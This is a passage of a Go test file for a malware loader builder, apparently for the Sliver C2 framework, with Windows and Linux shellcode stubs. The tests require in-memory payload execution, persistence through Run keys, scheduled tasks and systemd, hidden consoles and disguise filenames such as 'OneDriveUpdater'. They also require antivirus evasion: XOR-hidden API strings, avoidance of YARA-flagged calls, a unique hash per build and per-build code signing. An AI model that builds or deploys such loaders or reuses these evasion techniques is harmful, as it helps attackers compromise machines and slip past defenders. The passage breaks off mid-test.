package loader

import (
	"bytes"
	"compress/flate"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestNormalizeAndFilename(t *testing.T) {
	o := Options{Payload: []byte{1, 2, 3}, GOOS: "win", GOARCH: "x64", Name: "../evil name!.dll", Persistence: "RUNKEY_HKCU"}
	if err := o.Normalize(); err != nil {
		t.Fatal(err)
	}
	if o.GOOS != "windows" || o.GOARCH != "amd64" {
		t.Fatalf("os/arch = %s/%s", o.GOOS, o.GOARCH)
	}
	if o.Persistence != "runkey_hkcu" {
		t.Fatalf("persist = %s", o.Persistence)
	}
	if o.Name != "evilnamedll" {
		t.Fatalf("name = %q", o.Name)
	}
	if got := Filename("beacon", "windows"); got != "beacon_updater.exe" {
		t.Fatalf("windows filename = %s", got)
	}
	if got := Filename("beacon", "linux"); got != "beacon_updater" {
		t.Fatalf("linux filename = %s", got)
	}
}

func TestNormalizeRejectsBadPersist(t *testing.T) {
	o := Options{Payload: []byte{1}, GOOS: "linux", Persistence: "runkey_hkcu"}
	if err := o.Normalize(); err == nil {
		t.Fatal("expected persist/os mismatch")
	}
}

func TestNormalizeAllPersist(t *testing.T) {
	win := Options{Payload: []byte{1}, GOOS: "windows", Persistence: "all"}
	if err := win.Normalize(); err != nil {
		t.Fatal(err)
	}
	lin := Options{Payload: []byte{1}, GOOS: "linux", Persistence: "all"}
	if err := lin.Normalize(); err != nil {
		t.Fatal(err)
	}
	mac := Options{Payload: []byte{1}, GOOS: "darwin", Persistence: "all"}
	if err := mac.Normalize(); err == nil {
		t.Fatal("darwin has a single persist method; all should be rejected")
	}
}

func TestWindowsAllPersistCallsEveryMethod(t *testing.T) {
	src := windowsSource(Options{Persistence: "all", PersistName: "RuntimeBroker", HideConsole: true})
	if !strings.Contains(src, `persistMethod == "all"`) {
		t.Fatal("all persist must dispatch on persistMethod == all")
	}
	for _, fn := range []string{"persistRun(self)", "persistTask(self)", "persistStartup(self)"} {
		if !strings.Contains(src, fn) {
			t.Fatalf("all persist missing %s", fn)
		}
	}
}

func TestSanitizeStripsInjection(t *testing.T) {
	if got := sanitizeIdent(`"; os.Exit(1); //`, "x"); strings.ContainsAny(got, `";`) {
		t.Fatalf("unsanitized: %q", got)
	}
	if got := sanitizeIdent("9lives", "x"); got[0] < 'A' {
		t.Fatalf("must not start with digit: %q", got)
	}
}

func TestNeedsRDI(t *testing.T) {
	if !NeedsRDI("windows", []byte{'M', 'Z', 0, 0}) {
		t.Fatal("windows MZ should need RDI")
	}
	if NeedsRDI("windows", []byte{0x90, 0xC3}) {
		t.Fatal("raw shellcode should not need RDI")
	}
	if NeedsRDI("linux", []byte{'M', 'Z'}) {
		t.Fatal("linux wrap does not RDI")
	}
	pe := make([]byte, 0x80)
	pe[0], pe[1] = 'M', 'Z'
	pe[0x3c] = 0x40
	pe[0x40], pe[0x41] = 'P', 'E'
	if !LooksLikeFullPE(pe) {
		t.Fatal("full PE not detected")
	}
	if LooksLikeFullPE([]byte{'M', 'Z'}) {
		t.Fatal("truncated MZ is not a full PE")
	}
}

func TestWindowsSourceQuotesUserStrings(t *testing.T) {
	src := windowsSource(Options{
		XORKey:      `key"with"quotes`,
		Persistence: "runkey_hkcu",
		PersistName: "OneDriveUpdater",
		HideConsole: true,
	})
	if !strings.Contains(src, `persistMethod = "runkey_hkcu"`) {
		t.Fatal("missing persist method")
	}
	if !strings.Contains(src, strconv.Quote(`key"with"quotes`)) {
		t.Fatalf("xor key not quoted in source:\n%s", src[:400])
	}
	if strings.Contains(src, "syscall.Exec") {
		t.Fatal("windows stub should not contain unix exec")
	}
}

func TestUnixSourceHasDaemonizeAndPersist(t *testing.T) {
	src := unixSource(Options{Persistence: "systemd_user", PersistName: "helper", HideConsole: true, GOOS: "linux", GOARCH: "amd64"})
	for _, needle := range []string{"func daemonize()", "systemd_user", "Setsid", "ld-linux-x86-64", "sysMemfdCreate = 319", "8 << 20"} {
		if !strings.Contains(src, needle) {
			t.Fatalf("missing %q", needle)
		}
	}
}

func TestUnixSourceCallsPICAsFunction(t *testing.T) {
	src := unixSource(Options{GOOS: "linux", GOARCH: "amd64", PersistName: "x"})
	if strings.Contains(src, `syscall.Syscall(uintptr(unsafe.Pointer(&mem[0]))`) {
		t.Fatal("PIC must not be invoked as a Linux syscall trap")
	}
	if !strings.Contains(src, "func jump(code, stack uintptr)") {
		t.Fatal("missing assembly jump trampoline declaration")
	}
	if !strings.Contains(src, "jump(entry, stk)") {
		t.Fatal("missing PIC jump call")
	}
	if !strings.Contains(src, "sysFork        = 57") && !strings.Contains(src, "sysFork = 57") {
		t.Fatal("linux/amd64 stub must fork before jumping to PIC")
	}
	runIdx := strings.Index(src, "func run(buf []byte)")
	if runIdx < 0 {
		t.Fatal("missing run()")
	}
	runFn := src[runIdx:]
	if i := strings.Index(runFn, "func main()"); i > 0 {
		runFn = runFn[:i]
	}
	if !strings.Contains(runFn, "runELF(buf)") || !strings.Contains(runFn, "return") {
		t.Fatal("ELF path must return without mmap-as-PIC")
	}
	if !strings.Contains(src, "PROT_WRITE | syscall.PROT_EXEC") {
		t.Fatal("PIC map should try RWX so self-decoders can write")
	}
}

func TestWindowsSourceAVHygiene(t *testing.T) {
	src := windowsSource(Options{PersistName: "x", HideConsole: true, XORKey: "k", Persistence: "runkey_hkcu"})
	if !strings.Contains(src, "func jump(code, stack uintptr)") {
		t.Fatal("missing assembly jump trampoline")
	}
	if !strings.Contains(src, "jump(addr, stk)") {
		t.Fatal("missing PIC jump call")
	}
	if !strings.Contains(src, "8 << 20") {
		t.Fatal("windows PIC needs a dedicated stack")
	}
	if !strings.Contains(src, "1 << 6") {
		t.Fatal("Donut/SGN still need RWX (PAGE_EXECUTE_READWRITE = 1<<6)")
	}
	if strings.Contains(src, "CreateThread") || strings.Contains(src, "WaitForSingleObject") {
		t.Fatal("CreateThread/WaitForSingleObject are classic loader YARA")
	}
	for _, s := range []string{
		`"VirtualAlloc"`, `"VirtualProtect"`, `"kernel32.dll"`, `"ntdll.dll"`,
		`"GetConsoleWindow"`, `"FlushInstructionCache"`, `"powershell"`, `"schtasks"`,
		`CurrentVersion\Run`, `pageRWX`, `payload.bin`,
	} {
		if strings.Contains(src, s) {
			t.Fatalf("stub contains plaintext %q", s)
		}
	}
	if strings.Contains(src, "syscall.Exec") {
		t.Fatal("windows stub should not contain unix exec")
	}
	if !strings.Contains(src, "for i := 0; i < len(enc); i++") {
		t.Fatal("ds must XOR by byte index; range over a string skips UTF-8 continuation bytes")
	}
	if strings.Contains(src, "for i := range enc") {
		t.Fatal("ds must not range over the encoded name as a UTF-8 string")
	}
	if !strings.Contains(src, "select {}") {
		t.Fatal("windows stub must park the process if PIC returns")
	}
	if !strings.Contains(src, "labFast()") {
		t.Fatal("keep-alive must skip when SLIV_BG=1 so tests can return")
	}
}

func TestJumpWindowsAmd64StackAlignment(t *testing.T) {
	asm := jumpAsm()["jump_windows_amd64.s"]
	if strings.Contains(asm, "SUBQ $40, SP") {
		t.Fatal("SUB $40 breaks 16-byte alignment before CALL")
	}
	if !strings.Contains(asm, "SUBQ $32, SP") {
		t.Fatal("Win64 CALL needs 32-byte shadow space on a 16-aligned stack")
	}
}

func TestXORQuoteRoundTripAllNameKeys(t *testing.T) {
	names := []string{
		"kernel32.dll", "user32.dll", "advapi32.dll",
		"VirtualAlloc", "VirtualProtect", "FlushInstructionCache",
		"GetConsoleWindow", "ShowWindow", "FreeConsole",
		"GetTickCount", "Sleep", "GlobalMemoryStatusEx",
		"RegCreateKeyExW", "RegSetValueExW", "RegCloseKey",
		"schtasks", "/create", "ONLOGON", "APPDATA",
		`Software\Microsoft\Windows\CurrentVersion\Run`,
	}
	for k := 1; k <= 255; k++ {
		dk := byte(k)
		for _, name := range names {
			quoted := xorQuote(name, dk)
			enc, err := strconv.Unquote(quoted)
			if err != nil {
				t.Fatalf("k=%d name=%q: unquote: %v quoted=%s", k, name, err, quoted)
			}
			if len(enc) != len(name) {
				t.Fatalf("k=%d name=%q: encoded len %d want %d", k, name, len(enc), len(name))
			}
			got := make([]byte, len(enc))
			for i := 0; i < len(enc); i++ {
				got[i] = enc[i] ^ dk
			}
			if string(got) != name {
				t.Fatalf("k=%d name=%q: decoded %q", k, name, got)
			}
		}
	}
}

func TestMemfdNR(t *testing.T) {
	if memfdNR("linux", "amd64") != 319 {
		t.Fatal("amd64 memfd")
	}
	if memfdNR("darwin", "amd64") != 0 {
		t.Fatal("darwin has no memfd")
	}
}

func TestBuildLinuxAndWindows(t *testing.T) {
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	payload := bytesRepeat(0x90, 64)
	payload[len(payload)-1] = 0xC3

	linux, err := Build(Options{Payload: payload, GOOS: "linux", GOARCH: "amd64", Name: "tlinux", HideConsole: false})
	if err != nil {
		t.Fatalf("linux build: %v", err)
	}
	raw, err := base64.StdEncoding.DecodeString(linux.DataB64)
	if err != nil {
		t.Fatal(err)
	}
	if len(raw) < 4 || raw[0] != 0x7f || raw[1] != 'E' || raw[2] != 'L' || raw[3] != 'F' {
		t.Fatalf("linux output is not ELF (len=%d)", len(raw))
	}
	if linux.Filename != "tlinux_updater" {
		t.Fatalf("filename = %s", linux.Filename)
	}

	win, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "twin", HideConsole: true, Persistence: "runkey_hkcu", XORKey: "k"})
	if err != nil {
		skipIfNoMingw(t, err)
		t.Fatalf("windows build: %v", err)
	}
	wraw, err := base64.StdEncoding.DecodeString(win.DataB64)
	if err != nil {
		t.Fatal(err)
	}
	if len(wraw) < 2 || wraw[0] != 'M' || wraw[1] != 'Z' {
		t.Fatalf("windows output is not PE (len=%d)", len(wraw))
	}
	if win.Filename != "twin_updater.exe" {
		t.Fatalf("filename = %s", win.Filename)
	}
	if !win.HideConsole || win.Persistence != "runkey_hkcu" {
		t.Fatalf("flags not echoed: %+v", win)
	}
	assertNoLoaderIOCs(t, wraw, win.Engine)
}

// skipIfNoMingw turns a missing Windows cross-compiler into a skip so macOS dev
// boxes stay green. CI installs gcc-mingw-w64-x86-64, so there the Windows loader
// tests really run.
// Compression must actually shrink the first drop: the loader embeds a raw-deflate
// stream (Go loader: compress/flate; MinGW overlay: vendored tinfl) and inflates
// it in memory. Go's own test binary is a good stand-in for a Go implant's entropy.
func TestBuildCompressesPayload(t *testing.T) {
	self, err := os.Executable()
	if err != nil {
		t.Skip(err)
	}
	payload, err := os.ReadFile(self)
	if err != nil || len(payload) < 1<<20 {
		t.Skipf("no usable payload: %v", err)
	}
	// Both engines: Go loader everywhere, MinGW C stub when the cross-compiler
	// exists (CI installs it, so the C path is covered there).
	for _, forceGo := range []bool{true, false} {
		name := "mingw-c"
		if forceGo {
			name = "go"
		}
		plain, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", HideConsole: true, NoCompress: true, ForceGo: forceGo})
		if err != nil {
			if forceGo {
				t.Skip(err)
			}
			t.Logf("%s engine unavailable: %v", name, err)
			continue
		}
		packed, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", HideConsole: true, ForceGo: forceGo})
		if err != nil {
			t.Fatalf("%s compressed build failed: %v", name, err)
		}
		ratio := float64(packed.Size) / float64(plain.Size)
		t.Logf("%s: payload=%d plain_loader=%d compressed_loader=%d (%.1f%%) engine=%s",
			name, len(payload), plain.Size, packed.Size, ratio*100, packed.Engine)
		if packed.Size >= plain.Size*3/4 {
			t.Fatalf("%s compressed loader is %d bytes, plain %d — deflate did not take effect", name, packed.Size, plain.Size)
		}
		if packed.PayloadSize != len(payload) {
			t.Fatalf("%s payload size = %d, want %d", name, packed.PayloadSize, len(payload))
		}
		if packed.Size >= len(payload) {
			t.Fatalf("%s loader is bigger than the payload (%d >= %d)", name, packed.Size, len(payload))
		}
	}
}

// The generated Windows Go loader must inflate what prepareEmbed produced.
func TestEmbeddedPayloadRoundTrip(t *testing.T) {
	payload := bytes.Repeat([]byte("sliver-ui loader payload; "), 8000) // ~200 KiB, compressible
	key := "0123456789ABCDEF"
	opts := Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", XORKey: key}
	if err := opts.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&opts)
	if err := prepareEmbed(&opts); err != nil {
		t.Fatal(err)
	}
	if !opts.compressed || len(opts.embedBlob) == 0 {
		t.Fatal("prepareEmbed did not compress a compressible payload")
	}
	if opts.rawLen != len(payload) {
		t.Fatalf("rawLen = %d, want %d", opts.rawLen, len(payload))
	}
	// Mirror of the generated loader: XOR-mask off, then inflate.
	src := make([]byte, len(opts.embedBlob))
	copy(src, opts.embedBlob)
	xorInPlace(src, []byte(combinedXORKey(opts)))
	r := flate.NewReader(bytes.NewReader(src))
	defer r.Close()
	plain, err := io.ReadAll(r)
	if err != nil {
		t.Fatalf("inflate: %v", err)
	}
	if !bytes.Equal(plain, payload) {
		t.Fatalf("round trip mismatch: %d != %d bytes", len(plain), len(payload))
	}
}

// Tiny or already-compressed payloads stay plain (no deflate regression).
func TestPrepareEmbedSkipsUnprofitable(t *testing.T) {
	tiny := Options{Payload: []byte("short"), GOOS: "windows", GOARCH: "amd64"}
	if err := tiny.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&tiny)
	if err := prepareEmbed(&tiny); err != nil {
		t.Fatal(err)
	}
	if tiny.compressed {
		t.Fatal("tiny payload must not be compressed")
	}

	random := make([]byte, 64<<10)
	if _, err := rand.Read(random); err != nil {
		t.Fatal(err)
	}
	incompressible := Options{Payload: random, GOOS: "windows", GOARCH: "amd64"}
	if err := incompressible.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&incompressible)
	if err := prepareEmbed(&incompressible); err != nil {
		t.Fatal(err)
	}
	if incompressible.compressed {
		t.Fatal("incompressible payload must stay plain")
	}
}

// The stub inflates with vendored tinfl; verify it decodes exactly what Go's
// compress/flate produced (host cc/clang; skipped when no compiler is present).
func TestTinflMatchesGoDeflate(t *testing.T) {
	cc, err := exec.LookPath("cc")
	if err != nil {
		if cc, err = exec.LookPath("clang"); err != nil {
			t.Skip("no host C compiler")
		}
	}
	payload := make([]byte, 0, 300<<10)
	for i := 0; i < 6000; i++ {
		payload = append(payload, []byte("tinfl round trip; go implants are text-heavy\x00")...)
	}
	payload = append(payload, randBytes(8<<10)...)

	var deflated bytes.Buffer
	w, err := flate.NewWriter(&deflated, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := w.Write(payload); err != nil {
		t.Fatal(err)
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}

	dir := t.TempDir()
	if err := writeMiniz(dir); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "in.bin"), deflated.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	harness := `#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "miniz.h"
int main(int argc, char **argv) {
	FILE *f; long n; unsigned char *in; size_t raw_n, got; unsigned char *out;
	if (argc < 5) return 9;
	f = fopen(argv[1], "rb"); if (!f) return 1;
	fseek(f, 0, SEEK_END); n = ftell(f); fseek(f, 0, SEEK_SET);
	in = (unsigned char *)malloc((size_t)n);
	if (!in || fread(in, 1, (size_t)n, f) != (size_t)n) return 2;
	fclose(f);
	raw_n = (size_t)strtoul(argv[3], NULL, 10);
	out = (unsigned char *)malloc(raw_n ? raw_n : 1);
	if (!out) return 3;
	got = tinfl_decompress_mem_to_mem(out, raw_n, in, (size_t)n, TINFL_FLAG_USING_NON_WRAPPING_OUTPUT_BUF);
	if (got != raw_n) return 4;
	f = fopen(argv[2], "wb"); if (!f) return 5;
	if (fwrite(out, 1, raw_n, f) != raw_n) return 6;
	fclose(f);
	return 0;
}
`
	if err := os.WriteFile(filepath.Join(dir, "harness.c"), []byte(harness), 0o644); err != nil {
		t.Fatal(err)
	}
	bin := filepath.Join(dir, "harness")
	build := exec.Command(cc, "-O2", "-I", dir, "-o", bin, "harness.c", "miniz_tinfl.c", "-lm")
	build.Dir = dir
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("harness compile: %v\n%s", err, out)
	}
	run := exec.Command(bin, filepath.Join(dir, "in.bin"), filepath.Join(dir, "out.bin"), strconv.Itoa(len(payload)), "0")
	if out, err := run.CombinedOutput(); err != nil {
		t.Fatalf("harness run: %v\n%s", err, out)
	}
	got, err := os.ReadFile(filepath.Join(dir, "out.bin"))
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got, payload) {
		t.Fatalf("tinfl output mismatch: %d bytes vs %d expected", len(got), len(payload))
	}
	t.Logf("tinfl decoded %d bytes (deflate %d bytes, %.1f%%)", len(got), deflated.Len(), float64(deflated.Len())*100/float64(len(payload)))
}

// Trailer v2 layout must match what the C stub scans: XOR(deflate) || u64le(cmp)
// || u64le(raw) || magic8, with the raw length only present for compressed builds.
func TestOverlayTrailerLayout(t *testing.T) {
	payload := bytes.Repeat([]byte("overlay trailer; "), 5000)
	opts := Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", XORKey: "0123456789ABCDEF"}
	if err := opts.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&opts)
	if err := prepareEmbed(&opts); err != nil {
		t.Fatal(err)
	}
	if !opts.compressed {
		t.Fatal("payload should compress")
	}
	tr := overlayTrailer(opts)
	stub := Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", XORKey: "0123456789ABCDEF", NoCompress: true}
	if err := stub.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&stub)
	if err := prepareEmbed(&stub); err != nil {
		t.Fatal(err)
	}
	plain := overlayTrailer(stub)

	// v2: footer is 24 bytes.
	if len(tr) != len(opts.embedBlob)+24 {
		t.Fatalf("v2 trailer = %d bytes, want blob(%d)+24", len(tr), len(opts.embedBlob))
	}
	cmpLen := binary.LittleEndian.Uint64(tr[len(tr)-24:])
	rawLen := binary.LittleEndian.Uint64(tr[len(tr)-16:])
	if cmpLen != uint64(len(opts.embedBlob)) || rawLen != uint64(len(payload)) {
		t.Fatalf("footer cmp=%d raw=%d, want %d/%d", cmpLen, rawLen, len(opts.embedBlob), len(payload))
	}
	if !bytes.Equal(tr[len(tr)-8:], overlayMagic(opts)) {
		t.Fatal("magic mismatch at the end of the v2 trailer")
	}
	// v1 (uncompressed): footer is 16 bytes with the magic at 8.
	if len(plain) != len(payload)+16 {
		t.Fatalf("v1 trailer = %d bytes, want payload(%d)+16", len(plain), len(payload))
	}
	if !bytes.Equal(plain[len(plain)-8:], overlayMagic(stub)) {
		t.Fatal("magic mismatch at the end of the v1 trailer")
	}
}

// Dump the generated MinGW C stub so a container with the cross-compiler can
// build it and report the real first-drop size. Not part of the normal suite:
//
//	SLIVER_LOADER_C_OUT=/tmp/cstub SLIVER_LOADER_C_PAYLOAD=/tmp/sc.bin \
//	  go test ./internal/loader -run TestDumpCSource
func TestDumpCSource(t *testing.T) {
	dir := os.Getenv("SLIVER_LOADER_C_OUT")
	if dir == "" {
		t.Skip("set SLIVER_LOADER_C_OUT to dump the C stub")
	}
	payload, err := os.ReadFile(os.Getenv("SLIVER_LOADER_C_PAYLOAD"))
	if err != nil {
		t.Skipf("payload: %v", err)
	}
	opts := Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", HideConsole: true}
	if err := opts.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&opts)
	if err := prepareEmbed(&opts); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	// Default dump = section packing (no overlay). SLIVER_LOADER_C_MODE=overlay
	// dumps the legacy trailer variant for comparison.
	section := os.Getenv("SLIVER_LOADER_C_MODE") != "overlay"
	if section {
		if err := os.WriteFile(filepath.Join(dir, "main.c"), []byte(windowsMemSectionSource(opts)), 0o644); err != nil {
			t.Fatal(err)
		}
		blob := opts.embedBlob
		if blob == nil {
			blob = xorCopy(opts.Payload, combinedXORKey(opts))
		}
		if err := os.WriteFile(filepath.Join(dir, "cfg.dat"), blob, 0o600); err != nil {
			t.Fatal(err)
		}
		noise := opts.Noise
		if len(noise) > 1536 {
			noise = noise[:1536]
		}
		if err := os.WriteFile(filepath.Join(dir, "n.bin"), noise, 0o600); err != nil {
			t.Fatal(err)
		}
	} else {
		if err := os.WriteFile(filepath.Join(dir, "main.c"), []byte(windowsMemOverlaySource(opts)), 0o644); err != nil {
			t.Fatal(err)
		}
		tr := overlayTrailer(opts)
		if err := os.WriteFile(filepath.Join(dir, "trailer.bin"), tr, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := writeMiniz(dir); err != nil {
		t.Fatal(err)
	}
	meta := map[string]any{
		"compressed": opts.compressed,
		"packing":    map[bool]string{true: "section", false: "overlay"}[section],
		"payload":    len(payload),
		"blob":       len(opts.embedBlob),
		"compiler":   mingwCC(opts.GOARCH),
		"link":       "-lkernel32 -luser32 -ladvapi32 -lshell32 -lole32 -luuid",
	}
	raw, _ := json.MarshalIndent(meta, "", "  ")
	if err := os.WriteFile(filepath.Join(dir, "meta.json"), raw, 0o644); err != nil {
		t.Fatal(err)
	}
	t.Logf("wrote %s (%d payload, %d blob, packing=%v)", dir, len(payload), len(opts.embedBlob), section)
}

// Section packing is the default MinGW layout: the payload lives in .rdata via
// .incbin, so the stub has no overlay to read and no file I/O at all.
func TestMemSectionSourceHasNoOverlayPath(t *testing.T) {
	payload := bytes.Repeat([]byte("section packed payload; "), 4000)
	opts := Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", XORKey: "0123456789ABCDEF", HideConsole: true}
	if err := opts.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&opts)
	if err := prepareEmbed(&opts); err != nil {
		t.Fatal(err)
	}
	if !opts.compressed {
		t.Fatal("payload should compress")
	}
	src := windowsMemSectionSource(opts)

	for _, want := range []string{
		".incbin",
		`\"cfg.dat\"`,
		`\"n.bin\"`,
		"BLOB_N " + strconv.Itoa(len(opts.embedBlob)),
		"RAW_N " + strconv.Itoa(len(payload)),
		"tinfl_decompress_mem_to_mem",
		"VirtualProtect",
	} {
		if !strings.Contains(src, want) {
			t.Errorf("section stub is missing %q", want)
		}
	}
	// No overlay reader: no file handles, no PE header walk, no footer magic.
	for _, bad := range []string{
		"CreateFileW", "ReadFile", "SetFilePointer", "GetModuleFileNameW",
		"overlay_region_end", "overlay_magic", "FOOT_N",
	} {
		if strings.Contains(src, bad) {
			t.Errorf("section stub still contains overlay code %q", bad)
		}
	}
}

// Uncompressed section builds still embed the XOR'd payload and skip the RAW_N
// size constant (nothing to inflate).
func TestMemSectionSourceNoCompress(t *testing.T) {
	payload := bytes.Repeat([]byte{0x41}, 8192)
	opts := Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", XORKey: "0123456789ABCDEF", NoCompress: true}
	if err := opts.Normalize(); err != nil {
		t.Fatal(err)
	}
	mintUniqueness(&opts)
	if err := prepareEmbed(&opts); err != nil {
		t.Fatal(err)
	}
	if opts.compressed {
		t.Fatal("NoCompress must not deflate")
	}
	src := windowsMemSectionSource(opts)
	// The inflate branch must be compiled out: no miniz include, HAVE_DEFLATE 0.
	if strings.Contains(src, `#include "miniz.h"`) {
		t.Fatal("uncompressed section stub must not include miniz")
	}
	if !strings.Contains(src, "#define HAVE_DEFLATE 0") {
		t.Fatal("uncompressed section stub must set HAVE_DEFLATE 0")
	}
	if !strings.Contains(src, "#define BLOB_N "+strconv.Itoa(len(payload))) {
		t.Fatalf("BLOB_N should be the raw payload length:\n%s", src[:600])
	}
}

// EmbedMode is validated in Normalize so the API returns 400 instead of
// silently building something the operator did not ask for.
func TestEmbedModeNormalize(t *testing.T) {
	base := func(mode string) Options {
		return Options{Payload: []byte("x"), GOOS: "windows", GOARCH: "amd64", EmbedMode: mode}
	}
	for _, ok := range []string{"", "section", "overlay", "SECTION", " Overlay "} {
		o := base(ok)
		if err := o.Normalize(); err != nil {
			t.Errorf("mode %q rejected: %v", ok, err)
		}
	}
	o := base("packer")
	if err := o.Normalize(); err == nil {
		t.Fatal("unknown embed_mode must be rejected")
	}
}

func skipIfNoMingw(t *testing.T, err error) {
	t.Helper()
	if err != nil && strings.Contains(err.Error(), "mingw32-gcc not found") {
		t.Skipf("mingw cross-compiler missing on this host: %v", err)
	}
}

func utf16LE(s string) []byte {
	out := make([]byte, 0, len(s)*2)
	for i := 0; i < len(s); i++ {
		out = append(out, s[i], 0)
	}
	return out
}

func assertNoLoaderIOCs(t *testing.T, pe []byte, engine string) {
	t.Helper()
	// Sensitive strings that must stay XOR'd / absent in both Go and MinGW wraps.
	forbid := []string{
		"powershell", "schtasks", "payload.bin", "PAGE_EXECUTE_READWRITE",
		`Software\Microsoft\Windows\CurrentVersion\Run`,
	}
	// Go wrap resolves these by hash/dynamic import; MinGW puts them in the IAT.
	if engine != "mingw-c" && engine != "mingw-c-mem" && engine != "mingw-c-dll" {
		forbid = append(forbid,
			"VirtualProtect", "FlushInstructionCache", "GetConsoleWindow",
			"ShowWindow", "FreeConsole", "GetTickCount", "GlobalMemoryStatusEx",
		)
	}
	for _, s := range forbid {
		if bytes.Contains(pe, []byte(s)) {
			t.Errorf("PE contains plaintext %q", s)
		}
		if bytes.Contains(pe, utf16LE(s)) {
			t.Errorf("PE contains UTF-16 %q", s)
		}
	}
}

func TestWindowsPEEncryptsPayload(t *testing.T) {
	if _, err := lookGo(); err != nil {
		t.Skip(err)
	}
	marker := []byte("SLIVER_UI_PLAINTEXT_MARKER_7f3c")
	payload := append(bytesRepeat(0x41, 128), marker...)
	res, err := Build(Options{Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "encwin", HideConsole: true})
	if err != nil {
		skipIfNoMingw(t, err)
		t.Fatalf("windows build: %v", err)
	}
	raw, err := base64.StdEncoding.DecodeString(res.DataB64)
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(raw, marker) {
		t.Fatal("plaintext payload marker found in PE; embed must be XOR'd")
	}
	assertNoLoaderIOCs(t, raw, res.Engine)
	if p := os.Getenv("DUMP_PE"); p != "" {
		if err := os.WriteFile(p, raw, 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

func sha256hex(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func decodeResult(t *testing.T, res *Result) []byte {
	t.Helper()
	raw, err := base64.StdEncoding.DecodeString(res.DataB64)
	if err != nil {
		t.Fatal(err)
	}
	return raw
}

func TestBuildDiskDLLUniqueHash(t *testing.T) {
	if _, err := lookMingw("amd64"); err != nil {
		t.Skip(err)
	}
	// Minimal MZ stub — DiskDLL Build does not require a full PE parse.
	payload := make([]byte, 256)
	payload[0], payload[1] = 'M', 'Z'
	copy(payload[2:], []byte("diskdll-unique-fixture"))
	const key = "same-operator-key"
	a, err := Build(Options{
		Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "pack1",
		HideConsole: false, Persistence: PersistOff, XORKey: key,
		DiskDLL: true, DLLName: "pack1.dll", Export: "StartW",
	})
	if err != nil {
		t.Fatalf("build1: %v", err)
	}
	b, err := Build(Options{
		Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "pack2",
		HideConsole: false, Persistence: PersistOff, XORKey: key,
		DiskDLL: true, DLLName: "pack2.dll", Export: "StartW",
	})
	if err != nil {
		t.Fatalf("build2: %v", err)
	}
	ra, rb := decodeResult(t, a), decodeResult(t, b)
	if sha256hex(ra) == sha256hex(rb) {
		t.Fatal("DiskDLL builds with same operator key produced identical SHA-256")
	}
	if a.Engine != "mingw-c-dll" || b.Engine != "mingw-c-dll" {
		t.Fatalf("engine=%q/%q", a.Engine, b.Engine)
	}
	if a.DllDataB64 != "" || b.DllDataB64 != "" {
		t.Fatal("packed DiskDLL should not return separate dll_data_b64")
	}
	if _, err := lookOsslSignCode(); err == nil {
		if !a.Signed || !b.Signed {
			t.Fatalf("expected Authenticode when osslsigncode present (a=%v b=%v)", a.Signed, b.Signed)
		}
		if a.SignerCN == "" || b.SignerCN == "" || a.SignerCN == b.SignerCN {
			t.Fatalf("expected distinct per-build signer CN, got %q / %q", a.SignerCN, b.SignerCN)
		}
		assertDiskDLLTrailerFindable(t, ra)
		assertDiskDLLTrailerFindable(t, rb)
	}
}

func TestBuildMemOverlayUniqueHash(t *testing.T) {
	if _, err := lookMingw("amd64"); err != nil {
		t.Skip(err)
	}
	// Non-PE shellcode-shaped blob — the legacy overlay host (embed_mode=overlay).
	payload := make([]byte, 256)
	for i := range payload {
		payload[i] = byte(0x90 + (i % 7))
	}
	const key = "same-operator-key"
	signOff := false
	a, err := Build(Options{
		Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "mem1",
		HideConsole: false, Persistence: PersistOff, XORKey: key,
		EmbedMode: "overlay", SignAuthenticode: &signOff,
	})
	if err != nil {
		t.Fatalf("build1: %v", err)
	}
	b, err := Build(Options{
		Payload: payload, GOOS: "windows", GOARCH: "amd64", Name: "mem2",
		HideConsole: false, Persistence: PersistOff, XORKey: key,
		EmbedMode: "overlay", SignAuthenticode: &signOff,
	})
	if err != nil {
		t.Fatalf("build2: %v", err)
	}
	if a.Engine != "mingw-c-mem" || b.Engine != "mingw-c-mem" {
		t.Fatalf("engine=%q/%q want mingw-c-mem", a.Engine, b.Engine)
	}
	if a.Packing != "overlay" || b.Packing != "overlay" {
		t.Fatalf("packing=%q/%q want overlay", a.Packing, b.Packing)
	}
	if a.DllFilename != "" || b.DllFilename != "" {
